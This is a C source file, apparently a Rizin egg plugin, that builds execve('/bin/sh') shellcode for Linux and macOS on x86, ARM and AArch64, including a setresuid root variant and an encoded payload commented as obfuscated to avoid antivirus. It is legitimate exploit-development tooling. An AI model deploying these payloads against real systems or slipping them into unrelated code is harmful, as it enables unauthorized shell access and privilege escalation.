// SPDX-FileCopyrightText: 2011 pancake <pancake@nopcode.org>
// SPDX-License-Identifier: LGPL-3.0-only
#include <rz_egg.h>

#if 0
linux setresuid(0,0)+execv(/bin/sh)
31c031db31c999b0a4cd806a0b5851682f2f7368682f62696e89e35189e25389e1cd80

SETRESUID: (11 bytes)
"\x31\xc0\x31\xdb\x31\xc9\x99\xb0\xa4\xcd\x80"

BINSH: (24 bytes) (x86-32/64):
"\x6a\x0b\x58\x51\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x51\x89\xe2\x53\x89\xe1\xcd\x80";
#endif

// XXX: must obfuscate to avoid antivirus
// OSX
static ut8 x86_osx_suid_binsh[] =
	"\x41\xb0\x02\x49\xc1\xe0\x18\x49\x83\xc8\x17"
	/* suid */ "\x31\xff\x4c\x89\xc0\x0f\x05"
	"\xeb\x12\x5f\x49\x83\xc0\x24\x4c\x89\xc0\x48\x31\xd2\x52"
	"\x57\x48\x89\xe6\x0f\x05\xe8\xe9\xff\xff\xff"
	// CMD
	"\x2f\x62\x69\x6e\x2f\x73\x68";
static ut8 x86_osx_binsh[] =
	"\x41\xb0\x02\x49\xc1\xe0\x18\x49\x83\xc8\x17"
	// SUIDSH "\x31\xff\x4c\x89\xc0\x0f\x05"
	"\xeb\x12\x5f\x49\x83\xc0\x24\x4c\x89\xc0\x48\x31\xd2\x52"
	"\x57\x48\x89\xe6\x0f\x05\xe8\xe9\xff\xff\xff"
	// CMD
	"\x2f\x62\x69\x6e\x2f\x73\x68";

// linux
static ut8 x86_linux_binsh[] =
	"\x31\xc0\x50\x68"
	"\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e" // /bin/sh here
	"\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80";

#if 0
static ut8 x86_64_linux_binsh[] =
	"\x48\x31\xd2\x48\xbb\xff\x2f\x62\x69\x6e\x2f\x73\x68\x48\xc1\xeb\x08\x53"
	"\x48\xc1\xeb\x08\x53\x48\x89\xe7\x48\x31\xc0\x50\x57\x48\x89\xe6\xb0\x3b"
	"\x0f\x05\x6a\x01\x5f\x6a\x3c\x58\x0f\x05";
#endif

static ut8 x86_64_linux_binsh[] =
	"\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05";

static ut8 arm_linux_binsh[] =
	"\x02\x20\x42\xe0\x1c\x30\x8f\xe2\x04\x30\x8d\xe5"
	"\x08\x20\x8d\xe5\x13\x02\xa0\xe1\x07\x20\xc3\xe5\x04\x30\x8f\xe2"
	"\x04\x10\x8d\xe2\x01\x20\xc3\xe5\x0b\x0b\x90\xef"
	"\x2f\x62\x69\x6e\x2f\x73\x68"; // "/bin/sh";

static ut8 thumb_linux_binsh[] =
	"\x01\x30\x8f\xe2\x13\xff\x2f\xe1\x78\x46\x0c\x30\xc0\x46\x01\x90"
	"\x49\x1a\x92\x1a\x0b\x27\x01\xdf\x2f\x62\x69\x6e\x2f\x73\x68"; // "/bin/sh";

// Linux AArch64 execve("/bin/sh", NULL, NULL): x8=221, svc 0
static const ut8 arm64_linux_binsh[] =
	"\xe0\x45\x8c\xd2" // mov x0, 0x622f
	"\x20\xcd\xad\xf2" // movk x0, 0x6e69, lsl 16
	"\xe0\x65\xce\xf2" // movk x0, 0x732f, lsl 32
	"\x00\x0d\xe0\xf2" // movk x0, 0x68, lsl 48
	"\xff\x43\x00\xd1" // sub sp, sp, 0x10
	"\xe0\x03\x00\xf9" // str x0, [sp]
	"\xe0\x03\x00\x91" // mov x0, sp
	"\x01\x00\x80\xd2" // mov x1, 0
	"\x02\x00\x80\xd2" // mov x2, 0
	"\xa8\x1b\x80\xd2" // mov x8, 221
	"\x01\x00\x00\xd4"; // svc 0

// Darwin AArch64 execve("/bin/sh", NULL, NULL): x16=59, svc 0x80
static const ut8 arm64_darwin_binsh[] =
	"\xe0\x45\x8c\xd2" // mov x0, 0x622f
	"\x20\xcd\xad\xf2" // movk x0, 0x6e69, lsl 16
	"\xe0\x65\xce\xf2" // movk x0, 0x732f, lsl 32
	"\x00\x0d\xe0\xf2" // movk x0, 0x68, lsl 48
	"\xff\x43\x00\xd1" // sub sp, sp, 0x10
	"\xe0\x03\x00\xf9" // str x0, [sp]
	"\xe0\x03\x00\x91" // mov x0, sp
	"\x01\x00\x80\xd2" // mov x1, 0
	"\x02\x00\x80\xd2" // mov x2, 0
	"\x70\x07\x80\xd2" // mov x16, 59
	"\x01\x10\x00\xd4"; // svc 0x80

static RzBuffer *build(RzEgg *egg) {
	RzBuffer *buf = rz_buf_new_with_bytes(NULL, 0);
	const ut8 *sc = NULL;
	size_t sc_len = 0;
	int cd = 0;
	char *shell = rz_egg_option_get(egg, "cmd");
	char *suid = rz_egg_option_get(egg, "suid");
	// TODO: last char must not be \x00 .. or what? :D
	if (suid && *suid == 'f') { // false
		free(suid);
		suid = NULL;
	}
	switch (egg->os) {
	case RZ_EGG_OS_OSX:
	case RZ_EGG_OS_DARWIN:
	case RZ_EGG_OS_IOS:
	case RZ_EGG_OS_MACOS:
		switch (egg->arch) {
		case RZ_SYS_ARCH_X86:
			if (suid) {
				sc = x86_osx_suid_binsh;
				sc_len = sizeof(x86_osx_suid_binsh) - 1;
				cd = 7 + 36;
			} else {
				sc = x86_osx_binsh;
				sc_len = sizeof(x86_osx_binsh) - 1;
				cd = 36;
			}
			break;
		case RZ_SYS_ARCH_ARM:
			if (egg->bits == 64) {
				sc = arm64_darwin_binsh;
				sc_len = sizeof(arm64_darwin_binsh) - 1;
			} else {
				RZ_LOG_ERROR("Unsupported arch %d bits\n", egg->bits);
			}
			break;
		}
		break;
	case RZ_EGG_OS_LINUX:
		if (suid) {
			eprintf("no suid for this platform\n");
			RZ_FREE(suid);
		}
		switch (egg->arch) {
		case RZ_SYS_ARCH_X86:
			switch (egg->bits) {
			case 32:
				sc = x86_linux_binsh;
				sc_len = sizeof(x86_linux_binsh) - 1;
				break;
			case 64:
				sc = x86_64_linux_binsh;
				sc_len = sizeof(x86_64_linux_binsh) - 1;
				if (shell && *shell) {
					size_t len = strlen(shell);
					if (len > sizeof(st64) - 1) {
						*shell = 0;
						eprintf("Unsupported CMD length\n");
						break;
					}
					ut8 raw[sizeof(ut64)] = { 0 };
					memcpy(raw, shell, len);
					ut64 b = 0 - rz_read_le64(raw);
					ut8 enc[sizeof(ut64)];
					rz_write_le64(enc, b);
					cd = 4;
					rz_buf_set_bytes(buf, sc, sc_len);
					rz_buf_write_at(buf, cd, enc, sizeof(enc));
					sc = NULL;
				}
				break;
			default:
				eprintf("Unsupported arch %d bits\n", egg->bits);
			}
			break;
		case RZ_SYS_ARCH_ARM:
			switch (egg->bits) {
			case 16:
				sc = thumb_linux_binsh;
				sc_len = sizeof(thumb_linux_binsh) - 1;
				break;
			case 32:
				sc = arm_linux_binsh;
				sc_len = sizeof(arm_linux_binsh) - 1;
				break;
			case 64:
				sc = arm64_linux_binsh;
				sc_len = sizeof(arm64_linux_binsh) - 1;
				break;
			default:
				eprintf("Unsupported arch %d bits\n", egg->bits);
			}
			break;
		}
		break;
	default:
		eprintf("Unsupported os %x\n", egg->os);
		break;
	}

	if (sc) {
		rz_buf_set_bytes(buf, sc, sc_len);
		if (shell && *shell) {
			if (cd) {
				rz_buf_write_at(buf, cd, (const ut8 *)shell, strlen(shell) + 1);
			} else {
				eprintf("Cannot set shell\n");
			}
		}
	}
	free(suid);
	free(shell);
	if (rz_buf_size(buf) == 0) {
		rz_buf_free(buf);
		return NULL;
	}
	return buf;
}

// TODO: rename plugin to run
RzEggPlugin rz_egg_plugin_exec = {
	.name = "exec",
	.type = RZ_EGG_PLUGIN_SHELLCODE,
	.desc = "execute cmd=/bin/sh suid=false",
	.build = (void *)build
};

#ifndef RZ_PLUGIN_INCORE
RZ_API RzLibStruct rizin_plugin = {
	.type = RZ_LIB_TYPE_EGG,
	.data = &rz_egg_plugin_exec,
	.version = RZ_VERSION
};
#endif
